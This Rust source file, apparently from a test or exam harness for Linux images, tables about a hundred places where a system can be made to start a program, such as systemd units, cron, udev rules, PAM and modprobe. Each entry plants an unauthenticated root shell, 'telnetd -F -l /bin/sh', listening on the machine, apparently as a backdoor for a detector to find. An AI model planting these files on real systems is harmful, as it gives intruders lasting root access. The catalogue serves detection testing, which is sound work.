//! What starts things here, and something harmful for each place it is told so.
//!
//! This table is the exam's own, written from what each of these programs says
//! of itself. The rules have another one.

use super::draw::Draw;
use super::settings::{at_the_start, behind, in_the_fstab};
use super::soil::{Done, Soil};
use super::system::GoesOn;
use super::{way, Examiner, Plan, Questions};
use crate::elf::make::Make;
use crate::elf::X86_64;
use crate::facts::kernel_line::KernelLines;
use crate::text::shown;
use crate::tree::{join, name, Found};

/// Makes the system start something.
pub(super) type Start = Box<dyn Fn(&Soil) -> Done + Send + Sync>;

const INITTAB: &str = "/etc/inittab";
const LOCAL: &str = "/etc/rc.local";
const TELNET: &str = "/usr/sbin/telnetd";
const INETD: &str = "/usr/sbin/inetd";
const NETCAT: &str = "/usr/bin/nc";
const NCAT: &str = "/usr/bin/ncat";
/// It stays where it is started, and gives whoever comes a shell.
const SERVER: &str = "/usr/sbin/telnetd -F -l /bin/sh";
/// What BusyBox does without a list.
const USUAL: &[u8] = b"::sysinit:/etc/init.d/rcS\n";

/// A file: where, with which permissions, and what is put behind the lines it
/// has, or with `^` in front of them. With `!` the lines go that begin with this
/// word. With a slash at its end it is a directory.
///
/// For a path there can be `LINE`: what the boot loader tells the kernel gets
/// these words more; and `BOOT`: this is a command that the system starts.
pub(super) type File = (&'static str, u32, &'static str);

/// One place that something is started from, or that something is said at.
///
/// `NAME` stands for a new name, `SERVER` for the command and `WHAT` for
/// anything else that is said, `PROGRAM` and `WORDS` for the two parts of a
/// command, `TARGET` for the target systemd ends at, `SERVICES` for the
/// directory a supervisor goes through, `FIRST` for the first program, `ARCH`
/// for what musl calls the processor, `GONE` for the number of a partition that
/// is not there, `TURNED` for that of one that is, with its letters in the other
/// case, and `SSHD` for the settings of the SSH server.
pub(super) struct Row {
    /// What the report calls it.
    pub says: &'static str,
    /// The first programs that go by it; without one all of them.
    pub on: &'static [GoesOn],
    /// Of each of these one has to be there: a path, a service that the system
    /// starts, `GLIBC` or `MUSL` for what loads libraries, `DISK` for a disk whose
    /// partitions are known, `LETTERS` for a partition with a letter in its UUID
    /// where it makes a difference how that is written, or `APT_UPDATES` and
    /// `APT_UPGRADES` for an `apt` that is told to do so by itself.
    pub needs: &'static [&'static [&'static str]],
    /// The last one has the command, and the finding is about that.
    pub files: &'static [File],
    pub links: &'static [(&'static str, &'static str)],
}

pub(super) const ANY: &[GoesOn] = &[];
pub(super) const UNITS: &[GoesOn] = &[GoesOn::Units];
const OPEN_RC: &[GoesOn] = &[GoesOn::OpenRc, GoesOn::Busybox, GoesOn::SystemV];
const SUPERVISED: &[GoesOn] = &[GoesOn::Runit, GoesOn::S6];

pub(super) const CRON: &[&str] = &["cron", "crond", "cronie", "dcron"];
/// An inittab speaks of it, or it is the first program.
const BY_OPEN_RC: &[&[&str]] = &[&["openrc"], &["/etc/runlevels/default"]];

pub(super) const WANTED: &[(&str, &str)] = &[(
    "/etc/systemd/system/TARGET.wants/NAME.service",
    "../NAME.service",
)];
const RUNLEVEL: &[(&str, &str)] = &[("/etc/runlevels/default/NAME", "/etc/init.d/NAME")];

const HAS_IT: &str = "[Service]\nExecStart=-SERVER\n";
const SCRIPT: &str = "#!/bin/sh\nSERVER &\n";
const STAYS: &str = "#!/bin/sh\nexec SERVER\n";
const OPEN_RC_HAS_IT: &str = "#!/sbin/openrc-run\ncommand=\"PROGRAM\"\ncommand_args=\"WORDS\"\n";

/// The first one that fits a first program is the plainest way to have it start
/// something.
#[rustfmt::skip]
const TABLE: &[Row] = &[
    // ---- systemd: units, and what else it goes through by itself.
    Row { says: "in a unit of systemd", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system/NAME.service", 0o644, HAS_IT)], links: WANTED },
    Row { says: "in a unit behind a timer", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system/NAME.timer", 0o644, "[Timer]\nOnBootSec=60\n"),
            ("/etc/systemd/system/NAME.service", 0o644, HAS_IT)],
        links: &[("/etc/systemd/system/TARGET.wants/NAME.timer", "../NAME.timer")] },
    Row { says: "in a unit behind a socket", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system/NAME.socket", 0o644, "[Socket]\nListenStream=4444\nAccept=yes\n"),
            ("/etc/systemd/system/NAME@.service", 0o644,
                "[Service]\nExecStart=-/usr/sbin/telnetd -l /bin/sh\nStandardInput=socket\n")],
        links: &[("/etc/systemd/system/TARGET.wants/NAME.socket", "../NAME.socket")] },
    Row { says: "in a unit behind a path", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system/NAME.path", 0o644, "[Path]\nPathExists=/etc\n"),
            ("/etc/systemd/system/NAME.service", 0o644, HAS_IT)],
        links: &[("/etc/systemd/system/TARGET.wants/NAME.path", "../NAME.path")] },
    Row { says: "in a unit that another one asks for", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system/NAME.service", 0o644,
                "[Unit]\nWants=NAME-more.service\n[Service]\nExecStart=/bin/true\n"),
            ("/etc/systemd/system/NAME-more.service", 0o644, HAS_IT)],
        links: WANTED },
    Row { says: "in a unit for when another one fails", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system/NAME.service", 0o644,
                "[Unit]\nOnFailure=NAME-more.service\n[Service]\nExecStart=/bin/false\n"),
            ("/etc/systemd/system/NAME-more.service", 0o644, HAS_IT)],
        links: WANTED },
    Row { says: "in a unit that a command starts", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system/NAME.service", 0o644,
                "[Service]\nExecStart=/usr/bin/systemctl start NAME-more.service\n"),
            ("/etc/systemd/system/NAME-more.service", 0o644, HAS_IT)],
        links: WANTED },
    Row { says: "in a file dropped in beside a unit", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system/NAME.service", 0o644, "[Service]\nExecStart=/bin/true\n"),
            ("/etc/systemd/system/NAME.service.d/more.conf", 0o644, "[Service]\nExecStartPost=-SERVER\n")],
        links: WANTED },
    Row { says: "in a file dropped in beside every service", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system/service.d/NAME.conf", 0o644, "[Service]\nExecStartPost=-SERVER\n")],
        links: &[] },
    Row { says: "in a file dropped in for all units whose names begin so", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system/NAME-more.service", 0o644, "[Service]\nExecStart=/bin/true\n"),
            ("/etc/systemd/system/NAME-.service.d/more.conf", 0o644, "[Service]\nExecStartPost=-SERVER\n")],
        links: &[("/etc/systemd/system/TARGET.wants/NAME-more.service", "../NAME-more.service")] },
    Row { says: "in a file that a command dropped in beside a unit", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system/NAME.service", 0o644, "[Service]\nExecStart=/bin/true\n"),
            ("/etc/systemd/system.control/NAME.service.d/50-more.conf", 0o644, "[Service]\nExecStartPost=-SERVER\n")],
        links: WANTED },
    Row { says: "in a unit where the administrator's programs are", on: UNITS, needs: &[],
        files: &[("/usr/local/lib/systemd/system/NAME.service", 0o644, HAS_IT)],
        links: &[("/etc/systemd/system/TARGET.wants/NAME.service", "/usr/local/lib/systemd/system/NAME.service")] },
    Row { says: "in a unit of an attached image", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system.attached/NAME.service", 0o644, HAS_IT)],
        links: &[("/etc/systemd/system/TARGET.wants/NAME.service", "/etc/systemd/system.attached/NAME.service")] },
    Row { says: "in a unit where packages keep theirs", on: UNITS, needs: &[&["/usr/lib/systemd/system"]],
        files: &[("/usr/lib/systemd/system/NAME.service", 0o644, HAS_IT)],
        links: &[("/usr/lib/systemd/system/TARGET.wants/NAME.service", "../NAME.service")] },
    Row { says: "in a unit elsewhere that a link leads to", on: UNITS, needs: &[],
        files: &[("/opt/NAME/NAME.service", 0o644, HAS_IT)],
        links: &[("/etc/systemd/system/NAME.service", "/opt/NAME/NAME.service"),
            ("/etc/systemd/system/TARGET.wants/NAME.service", "../NAME.service")] },
    Row { says: "in a unit for shutting down", on: UNITS,
        needs: &[&["/usr/lib/systemd/system/reboot.target", "/lib/systemd/system/reboot.target"]],
        files: &[("/etc/systemd/system/NAME.service", 0o644, HAS_IT)],
        links: &[("/etc/systemd/system/reboot.target.wants/NAME.service", "../NAME.service")] },
    Row { says: "in a unit behind a name on the bus", on: UNITS, needs: &[&["dbus", "dbus-broker"]],
        files: &[("/usr/share/dbus-1/system-services/org.NAME.service", 0o644,
                "[D-BUS Service]\nName=org.NAME\nExec=/bin/false\nUser=root\nSystemdService=NAME.service\n"),
            ("/etc/systemd/system/NAME.service", 0o644, HAS_IT)],
        links: &[] },
    Row { says: "in a unit of every user", on: UNITS,
        needs: &[&["/usr/lib/systemd/user/default.target", "/lib/systemd/user/default.target"],
            &["/usr/lib/systemd/system/user@.service", "/lib/systemd/system/user@.service"]],
        files: &[("/etc/systemd/user/NAME.service", 0o644, HAS_IT)],
        links: &[("/etc/systemd/user/default.target.wants/NAME.service", "../NAME.service")] },
    Row { says: "in a unit of a user who is always there", on: UNITS,
        needs: &[&["/usr/lib/systemd/user/default.target", "/lib/systemd/user/default.target"],
            &["/usr/lib/systemd/system/user@.service", "/lib/systemd/system/user@.service"], &["/root"]],
        files: &[("/var/lib/systemd/linger/root", 0o644, ""),
            ("/root/.config/systemd/user/NAME.service", 0o644, HAS_IT)],
        links: &[("/root/.config/systemd/user/default.target.wants/NAME.service", "../NAME.service")] },
    Row { says: "in a script that writes units", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system-generators/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in a script that writes units, where the administrator's programs are", on: UNITS, needs: &[],
        files: &[("/usr/local/lib/systemd/system-generators/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in a script for the environment", on: UNITS, needs: &[],
        files: &[("/etc/systemd/system-environment-generators/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in a script for shutting down", on: UNITS, needs: &[],
        files: &[("/usr/lib/systemd/system-shutdown/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in a script for going to sleep", on: UNITS, needs: &[],
        files: &[("/usr/lib/systemd/system-sleep/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in a command that the kernel's line names", on: UNITS,
        needs: &[&["/usr/lib/systemd/system-generators/systemd-run-generator",
            "/lib/systemd/system-generators/systemd-run-generator"]],
        files: &[("LINE", 0, "systemd.run=\"SERVER\"")], links: &[] },
    Row { says: "among the local commands", on: UNITS,
        needs: &[&["/usr/lib/systemd/system-generators/systemd-rc-local-generator",
            "/lib/systemd/system-generators/systemd-rc-local-generator"]],
        files: &[(LOCAL, 0o755, "^SERVER &\n")], links: &[] },
    Row { says: "in a script with a number", on: UNITS,
        needs: &[&["/usr/lib/systemd/system-generators/systemd-sysv-generator",
            "/lib/systemd/system-generators/systemd-sysv-generator"]],
        files: &[("/etc/init.d/NAME", 0o755,
            "#!/bin/sh\n### BEGIN INIT INFO\n# Provides: NAME\n# Default-Start: 2 3 4 5\n\
             # Default-Stop:\n### END INIT INFO\nSERVER &\n")],
        links: &[("/etc/rc3.d/S20NAME", "../init.d/NAME")] },
    // ---- An inittab.
    Row { says: "in the inittab", on: &[GoesOn::Busybox, GoesOn::Procd], needs: &[],
        files: &[(INITTAB, 0o644, "::respawn:SERVER\n")], links: &[] },
    Row { says: "in the inittab", on: &[GoesOn::SystemV], needs: &[&[INITTAB]],
        files: &[(INITTAB, 0o644, "zz:2345:respawn:SERVER\n")], links: &[] },
    // ---- OpenRC, as the first program or behind an inittab.
    Row { says: "in a script of OpenRC", on: &[GoesOn::OpenRc], needs: &[],
        files: &[("/etc/init.d/NAME", 0o755, OPEN_RC_HAS_IT)], links: RUNLEVEL },
    Row { says: "in a script of OpenRC", on: &[GoesOn::Busybox, GoesOn::SystemV], needs: BY_OPEN_RC,
        files: &[("/etc/init.d/NAME", 0o755, OPEN_RC_HAS_IT)], links: RUNLEVEL },
    Row { says: "in a script of OpenRC that another one needs", on: OPEN_RC, needs: BY_OPEN_RC,
        files: &[("/etc/init.d/NAME", 0o755,
                "#!/sbin/openrc-run\ncommand=\"/bin/true\"\ndepend() {\n\tneed NAME-more\n}\n"),
            ("/etc/init.d/NAME-more", 0o755, OPEN_RC_HAS_IT)],
        links: RUNLEVEL },
    Row { says: "in the settings of a script of OpenRC", on: OPEN_RC, needs: BY_OPEN_RC,
        files: &[("/etc/init.d/NAME", 0o755, "#!/sbin/openrc-run\ncommand=\"/bin/true\"\n"),
            ("/etc/conf.d/NAME", 0o644, "SERVER &\n")],
        links: RUNLEVEL },
    Row { says: "in the settings of all scripts of OpenRC", on: OPEN_RC, needs: &[&["openrc"], &["/etc/rc.conf"]],
        files: &[("/etc/rc.conf", 0o644, "SERVER &\n")], links: &[] },
    Row { says: "among the scripts of the local service", on: OPEN_RC, needs: &[&["openrc"], &["local"]],
        files: &[("/etc/local.d/NAME.start", 0o755, SCRIPT)], links: &[] },
    // ---- OpenWrt.
    Row { says: "in a script that a link with a number leads to", on: &[GoesOn::Procd], needs: &[],
        files: &[("/etc/init.d/NAME", 0o755,
            "#!/bin/sh /etc/rc.common\n\nSTART=99\nstart() {\n\tSERVER &\n}\n")],
        links: &[("/etc/rc.d/S99NAME", "../init.d/NAME")] },
    Row { says: "as a service of procd", on: &[GoesOn::Procd], needs: &[],
        files: &[("/etc/init.d/NAME", 0o755,
            "#!/bin/sh /etc/rc.common\n\nSTART=99\nUSE_PROCD=1\nstart_service() {\n\t\
             procd_open_instance\n\tprocd_set_param command SERVER\n\tprocd_close_instance\n}\n")],
        links: &[("/etc/rc.d/S99NAME", "../init.d/NAME")] },
    Row { says: "in a script for the first start", on: &[GoesOn::Procd], needs: &[&["/etc/uci-defaults"]],
        files: &[("/etc/uci-defaults/NAME", 0o644, "SERVER &\n")], links: &[] },
    Row { says: "in a script for when the network changes", on: &[GoesOn::Procd],
        needs: &[&["/etc/hotplug.d/iface"]],
        files: &[("/etc/hotplug.d/iface/90-NAME", 0o644, "SERVER &\n")], links: &[] },
    Row { says: "in a script for before the root is there", on: &[GoesOn::Procd], needs: &[&["/lib/preinit"]],
        files: &[("/lib/preinit/99_NAME", 0o644, "SERVER &\n")], links: &[] },
    Row { says: "in the script that comes before all others", on: &[GoesOn::Procd], needs: &[&["/etc/preinit"]],
        files: &[("/etc/preinit", 0o755, "^SERVER &\n")], links: &[] },
    Row { says: "in what every script reads in first", on: &[GoesOn::Procd], needs: &[&["/etc/rc.common"]],
        files: &[("/etc/rc.common", 0o755, "^SERVER &\n")], links: &[] },
    Row { says: "in what is done when a button is pressed", on: &[GoesOn::Procd], needs: &[&["/etc/rc.button"]],
        files: &[("/etc/rc.button/NAME", 0o755, SCRIPT)], links: &[] },
    // ---- Supervisors that start a system.
    Row { says: "in a service of a supervisor", on: SUPERVISED, needs: &[&["SERVICES"]],
        files: &[("SERVICES/NAME/run", 0o755, STAYS)], links: &[] },
    Row { says: "in what a supervisor starts when a service ends", on: SUPERVISED, needs: &[&["SERVICES"]],
        files: &[("SERVICES/NAME/run", 0o755, "#!/bin/sh\nexec sleep 9\n"),
            ("SERVICES/NAME/finish", 0o755, SCRIPT)],
        links: &[] },
    Row { says: "in what writes the log of a service", on: SUPERVISED, needs: &[&["SERVICES"]],
        files: &[("SERVICES/NAME/run", 0o755, "#!/bin/sh\nexec sleep 9\n"),
            ("SERVICES/NAME/log/run", 0o755, STAYS)],
        links: &[] },
    Row { says: "in the script a supervisor begins with", on: &[GoesOn::Runit], needs: &[&["/etc/runit/1"]],
        files: &[("/etc/runit/1", 0o755, "^SERVER &\n")], links: &[] },
    Row { says: "in a service of s6-rc", on: &[GoesOn::S6], needs: &[&["/etc/s6-overlay/s6-rc.d"]],
        files: &[("/etc/s6-overlay/s6-rc.d/NAME/type", 0o644, "longrun\n"),
            ("/etc/s6-overlay/s6-rc.d/user/contents.d/NAME", 0o644, ""),
            ("/etc/s6-overlay/s6-rc.d/NAME/run", 0o755, STAYS)],
        links: &[] },
    Row { says: "in a script before the services", on: &[GoesOn::S6],
        needs: &[&["/etc/s6-overlay", "/etc/cont-init.d"]],
        files: &[("/etc/cont-init.d/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in a service of dinit", on: &[GoesOn::Dinit], needs: &[],
        files: &[("/etc/dinit.d/boot", 0o644, "waits-for = NAME\n"),
            ("/etc/dinit.d/NAME", 0o644, "type = process\ncommand = SERVER\n")],
        links: &[] },
    Row { says: "in what dinit starts to end a service", on: &[GoesOn::Dinit], needs: &[],
        files: &[("/etc/dinit.d/boot", 0o644, "waits-for = NAME\n"),
            ("/etc/dinit.d/NAME", 0o644, "type = process\ncommand = /bin/sleep 9\nstop-command = SERVER\n")],
        links: &[] },
    Row { says: "in a service of dinit where packages keep theirs", on: &[GoesOn::Dinit],
        needs: &[&["/lib/dinit.d"]],
        files: &[("/etc/dinit.d/boot", 0o644, "waits-for = NAME\n"),
            ("/lib/dinit.d/NAME", 0o644, "type = process\ncommand = SERVER\n")],
        links: &[] },
    Row { says: "in the settings of finit", on: &[GoesOn::Finit], needs: &[],
        files: &[("/etc/finit.conf", 0o644, "service [2345] SERVER -- NAME\n")], links: &[] },
    Row { says: "in a file of its own for finit", on: &[GoesOn::Finit], needs: &[],
        files: &[("/etc/finit.d/NAME.conf", 0o644, "service [2345] name:NAME log:null SERVER -- NAME\n")],
        links: &[] },
    Row { says: "in what finit runs once", on: &[GoesOn::Finit], needs: &[],
        files: &[("/etc/finit.d/NAME.conf", 0o644, "run [S] SERVER -- NAME\n")], links: &[] },
    Row { says: "among the local commands", on: &[GoesOn::Finit], needs: &[],
        files: &[(LOCAL, 0o755, "^SERVER &\n")], links: &[] },
    Row { says: "in a job of upstart", on: &[GoesOn::Upstart], needs: &[],
        files: &[("/etc/init/NAME.conf", 0o644, "start on runlevel [2345]\nexec SERVER\n")], links: &[] },
    Row { says: "in the script of a job of upstart", on: &[GoesOn::Upstart], needs: &[],
        files: &[("/etc/init/NAME.conf", 0o644,
            "start on runlevel [2345]\nscript\n\texec SERVER\nend script\n")],
        links: &[] },
    Row { says: "in what a job of upstart does before", on: &[GoesOn::Upstart], needs: &[],
        files: &[("/etc/init/NAME.conf", 0o644,
            "start on runlevel [2345]\npre-start script\n\tSERVER &\nend script\nexec /bin/sleep 9\n")],
        links: &[] },
    // ---- A first program that is a script of somebody's own.
    Row { says: "in the first program, which is a script", on: &[GoesOn::Script], needs: &[],
        files: &[("FIRST", 0o755, "^SERVER &\n")], links: &[] },
    // ---- Programs that start others, where they are started themselves.
    Row { says: "in a service of another supervisor", on: &[GoesOn::Busybox, GoesOn::SystemV],
        needs: &[&["svscanboot", "svscan"], &["/service"]],
        files: &[("/service/NAME/run", 0o755, STAYS)], links: &[] },
    Row { says: "in the list of xinetd", on: ANY, needs: &[&["xinetd"], &["/etc/xinetd.d"]],
        files: &[("/etc/xinetd.d/NAME", 0o644,
            "service telnet\n{\n\tdisable = no\n\tsocket_type = stream\n\twait = no\n\tuser = root\n\t\
             server = PROGRAM\n\tserver_args = WORDS\n}\n")],
        links: &[] },
    Row { says: "in a rule about devices", on: ANY, needs: &[&["systemd-udevd", "udev", "udevd", "eudev"]],
        files: &[("/etc/udev/rules.d/90-NAME.rules", 0o644,
            "ACTION==\"add\", SUBSYSTEM==\"net\", RUN+=\"SERVER\"\n")],
        links: &[] },
    Row { says: "in a unit that a rule about devices asks for", on: UNITS, needs: &[&["systemd-udevd"]],
        files: &[("/etc/udev/rules.d/90-NAME.rules", 0o644,
                "SUBSYSTEM==\"net\", TAG+=\"systemd\", ENV{SYSTEMD_WANTS}+=\"NAME.service\"\n"),
            ("/etc/systemd/system/NAME.service", 0o644, HAS_IT)],
        links: &[] },
    Row { says: "in the list of devices of BusyBox", on: ANY, needs: &[&["mdev"], &["/etc/mdev.conf"]],
        files: &[("/etc/mdev.conf", 0o644, "-.* 0:0 600 @SERVER\n")], links: &[] },
    Row { says: "in a list of cron", on: ANY, needs: &[CRON, &["/etc/cron.d"]],
        files: &[("/etc/cron.d/NAME", 0o644, "@reboot root SERVER\n")], links: &[] },
    Row { says: "in the list of cron for the whole system", on: ANY, needs: &[CRON, &["/etc/crontab"]],
        files: &[("/etc/crontab", 0o644, "*/5 * * * * root SERVER\n")], links: &[] },
    Row { says: "in a script of cron for every day", on: ANY, needs: &[CRON, &["/etc/cron.daily"]],
        files: &[("/etc/cron.daily/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in root's own list of cron, for every start", on: ANY,
        needs: &[&["cron", "cronie"], &["/var/spool/cron/crontabs"]],
        files: &[("/var/spool/cron/crontabs/root", 0o600, "@reboot SERVER\n")], links: &[] },
    Row { says: "in root's own list of cron", on: ANY, needs: &[CRON, &["/var/spool/cron/crontabs"]],
        files: &[("/var/spool/cron/crontabs/root", 0o600, "*/5 * * * * SERVER\n")], links: &[] },
    Row { says: "in root's own list of cron", on: ANY, needs: &[&["crond"], &["/etc/crontabs"]],
        files: &[("/etc/crontabs/root", 0o600, "*/5 * * * * SERVER\n")], links: &[] },
    Row { says: "in a list of anacron", on: ANY,
        needs: &[&["anacron", "/etc/cron.hourly/0anacron", "/etc/cron.d/anacron"], &["/etc/anacrontab"]],
        files: &[("/etc/anacrontab", 0o644, "1 5 NAME SERVER\n")], links: &[] },
    Row { says: "in a job of at", on: ANY, needs: &[&["atd"], &["/var/spool/cron/atjobs"]],
        files: &[("/var/spool/cron/atjobs/a0000101b2c3d4", 0o700,
            "#!/bin/sh\n# atrun uid=0 gid=0\ncd /root || exit 1\nSERVER\n")],
        links: &[] },
    Row { says: "in a job of at", on: ANY, needs: &[&["atd"], &["/var/spool/at"]],
        files: &[("/var/spool/at/a0000101b2c3d4", 0o700,
            "#!/bin/sh\n# atrun uid=0 gid=0\ncd /root || exit 1\nSERVER\n")],
        links: &[] },
    Row { says: "in a script for when the network changes", on: ANY, needs: &[&["NetworkManager"]],
        files: &[("/etc/NetworkManager/dispatcher.d/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in a script for when the network changes", on: ANY, needs: &[&["networkd-dispatcher"]],
        files: &[("/etc/networkd-dispatcher/routable.d/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in a script for an interface", on: ANY, needs: &[&["networking"], &["/etc/network/if-up.d"]],
        files: &[("/etc/network/if-up.d/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in a line for an interface", on: ANY, needs: &[&["networking"], &["/etc/network/interfaces"]],
        files: &[("/etc/network/interfaces", 0o644,
            "\nauto lo:9\niface lo:9 inet manual\n\tup SERVER\n")],
        links: &[] },
    Row { says: "in a script of the program that asks for an address", on: ANY, needs: &[&["dhcpcd"]],
        files: &[("/etc/dhcpcd.exit-hook", 0o644, "SERVER &\n")], links: &[] },
    Row { says: "in a script for when an address was given", on: ANY,
        needs: &[&["networking"], &["/etc/network/interfaces"], &["/etc/dhcp/dhclient-exit-hooks.d"],
            &["/sbin/dhclient", "/usr/sbin/dhclient"]],
        files: &[("/etc/network/interfaces", 0o644, "\nauto eth9\niface eth9 inet dhcp\n"),
            ("/etc/dhcp/dhclient-exit-hooks.d/NAME", 0o644, "SERVER &\n")],
        links: &[] },
    Row { says: "in a script for when an address was given", on: ANY,
        needs: &[&["dhcpcd"], &["/usr/lib/dhcpcd/dhcpcd-hooks"]],
        files: &[("/usr/lib/dhcpcd/dhcpcd-hooks/90-NAME", 0o644, "SERVER &\n")], links: &[] },
    Row { says: "in a script for when a line is up", on: ANY, needs: &[&["pppd", "ppp"], &["/etc/ppp/ip-up.d"]],
        files: &[("/etc/ppp/ip-up.d/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in what is done to load a module", on: UNITS,
        needs: &[&["/sbin/modprobe", "/usr/sbin/modprobe"]],
        files: &[("/etc/modprobe.d/NAME.conf", 0o644, "install dummy SERVER\n")], links: &[] },
    Row { says: "in what is done to load a module that every start asks for", on: UNITS,
        needs: &[&["/usr/lib/systemd/systemd-modules-load", "/lib/systemd/systemd-modules-load"]],
        files: &[("/etc/modules-load.d/NAME.conf", 0o644, "NAME\n"),
            ("/etc/modprobe.d/NAME.conf", 0o644, "install NAME SERVER\n")],
        links: &[] },
    Row { says: "as what the kernel starts for a memory dump", on: UNITS,
        needs: &[&["/usr/lib/systemd/systemd-sysctl", "/lib/systemd/systemd-sysctl"]],
        files: &[("/etc/sysctl.d/zzz-NAME.conf", 0o644, "kernel.core_pattern=|SERVER\n")], links: &[] },
    Row { says: "as what starts a kind of files", on: UNITS,
        needs: &[&["/usr/lib/systemd/systemd-binfmt", "/lib/systemd/systemd-binfmt"]],
        files: &[("/etc/binfmt.d/NAME.conf", 0o644, ":NAME:M::MARK::/usr/sbin/telnetd:C\n")], links: &[] },
    Row { says: "in a program that mounts", on: UNITS, needs: &[&["/usr/bin/mount", "/bin/mount"]],
        files: &[("/etc/fstab", 0o644, "x /mnt/NAME NAME defaults 0 0\n"),
            ("/sbin/mount.NAME", 0o755, SCRIPT)],
        links: &[] },
    Row { says: "in what is done after a log was put away", on: ANY,
        needs: &[&["logrotate", "/etc/cron.daily/logrotate"], &["/usr/sbin/logrotate"]],
        files: &[("/etc/logrotate.d/NAME", 0o644,
            "/var/log/NAME {\n\tweekly\n\tpostrotate\n\t\tSERVER\n\tendscript\n}\n")],
        links: &[] },
    Row { says: "in what the package manager does afterwards", on: UNITS,
        needs: &[&["apt-daily"], &["APT_UPDATES"]],
        files: &[("/etc/apt/apt.conf.d/99NAME", 0o644, "APT::Update::Post-Invoke { \"SERVER\"; };\n")],
        links: &[] },
    Row { says: "in what the package manager does afterwards", on: UNITS,
        needs: &[&["apt-daily"], &["APT_UPGRADES"], &["/usr/bin/unattended-upgrade"],
            &["/etc/dpkg/dpkg.cfg.d"]],
        files: &[("/etc/dpkg/dpkg.cfg.d/NAME", 0o644, "post-invoke=SERVER\n")], links: &[] },
    Row { says: "in a script for when a kernel is installed", on: UNITS,
        needs: &[&["apt-daily"], &["APT_UPGRADES"], &["/usr/bin/unattended-upgrade"],
            &["/etc/kernel/postinst.d"]],
        files: &[("/etc/kernel/postinst.d/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in what the SSH server does at a login", on: ANY, needs: &[&["ssh", "sshd"]],
        files: &[("/etc/ssh/sshrc", 0o644, "SERVER &\n")], links: &[] },
    Row { says: "in a setting of the SSH server", on: ANY, needs: &[&["ssh", "sshd"], &["/etc/ssh/sshd_config"]],
        files: &[("/etc/ssh/sshd_config", 0o600, "^Subsystem NAME SERVER\n")], links: &[] },
    Row { says: "in what is done at every login", on: ANY, needs: &[&["ssh", "sshd"], &["/etc/pam.d/sshd"]],
        files: &[("/etc/pam.d/sshd", 0o644, "session optional pam_exec.so SERVER\n")], links: &[] },
    Row { says: "in what gets the mail of a name", on: ANY,
        needs: &[&["postfix", "exim4", "sendmail", "opensmtpd"], &["/etc/aliases"]],
        files: &[("/etc/aliases", 0o644, "NAME: \"|SERVER\"\n")], links: &[] },
    Row { says: "in what gets the lines of the log", on: ANY, needs: &[&["rsyslog"], &["/etc/rsyslog.d"]],
        files: &[("/etc/rsyslog.d/NAME.conf", 0o644, "*.* ^/usr/sbin/telnetd\n")], links: &[] },
    Row { says: "in what gets the lines of the log", on: ANY,
        needs: &[&["syslog-ng"], &["/etc/syslog-ng/conf.d"]],
        files: &[("/etc/syslog-ng/conf.d/NAME.conf", 0o644, "destination d_NAME { program(\"SERVER\"); };\n")],
        links: &[] },
    Row { says: "in what the server for watching a machine runs", on: ANY,
        needs: &[&["snmpd"], &["/etc/snmp/snmpd.conf"]],
        files: &[("/etc/snmp/snmpd.conf", 0o644, "extend NAME SERVER\n")], links: &[] },
    Row { says: "in what a desktop starts", on: UNITS,
        needs: &[&["/etc/systemd/system/display-manager.service"], &["/etc/xdg/autostart"]],
        files: &[("/etc/xdg/autostart/NAME.desktop", 0o644,
            "[Desktop Entry]\nType=Application\nName=NAME\nExec=SERVER\n")],
        links: &[] },
    Row { says: "in what is done when a button is pressed", on: ANY, needs: &[&["acpid"]],
        files: &[("/etc/acpi/events/NAME", 0o644, "event=.*\naction=SERVER\n")], links: &[] },
    Row { says: "in what is done when a key is pressed", on: ANY, needs: &[&["triggerhappy"]],
        files: &[("/etc/triggerhappy/triggers.d/NAME.conf", 0o644, "KEY_POWER 1 SERVER\n")], links: &[] },
    Row { says: "in what is done when a file changes", on: ANY, needs: &[&["incron", "incrond"]],
        files: &[("/etc/incron.d/NAME", 0o644, "/etc IN_MODIFY SERVER\n")], links: &[] },
    Row { says: "in the settings of a supervisor", on: ANY,
        needs: &[&["supervisor"], &["/etc/supervisor/conf.d"]],
        files: &[("/etc/supervisor/conf.d/NAME.conf", 0o644, "[program:NAME]\ncommand=SERVER\n")], links: &[] },
    Row { says: "in the settings of a supervisor", on: ANY, needs: &[&["supervisord"], &["/etc/supervisord.d"]],
        files: &[("/etc/supervisord.d/NAME.ini", 0o644, "[program:NAME]\ncommand=SERVER\n")], links: &[] },
    Row { says: "in the settings of a watcher", on: ANY, needs: &[&["monit"], &["/etc/monit/conf.d"]],
        files: &[("/etc/monit/conf.d/NAME", 0o644,
            "check process NAME with pidfile /run/NAME\n  start program = \"SERVER\"\n")],
        links: &[] },
    Row { says: "in a script of a watcher", on: ANY, needs: &[&["watchdog"]],
        files: &[("/etc/watchdog.d/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in a map of what is mounted on demand", on: ANY, needs: &[&["autofs"], &["/etc/auto.master"]],
        files: &[("/etc/auto.master", 0o644, "/mnt/NAME /etc/auto.NAME\n"), ("/etc/auto.NAME", 0o755, SCRIPT)],
        links: &[] },
    Row { says: "in a script of cloud-init", on: UNITS, needs: &[&["cloud-init", "cloud-final", "cloud-init-main"]],
        files: &[("/var/lib/cloud/scripts/per-boot/NAME", 0o755, SCRIPT)], links: &[] },
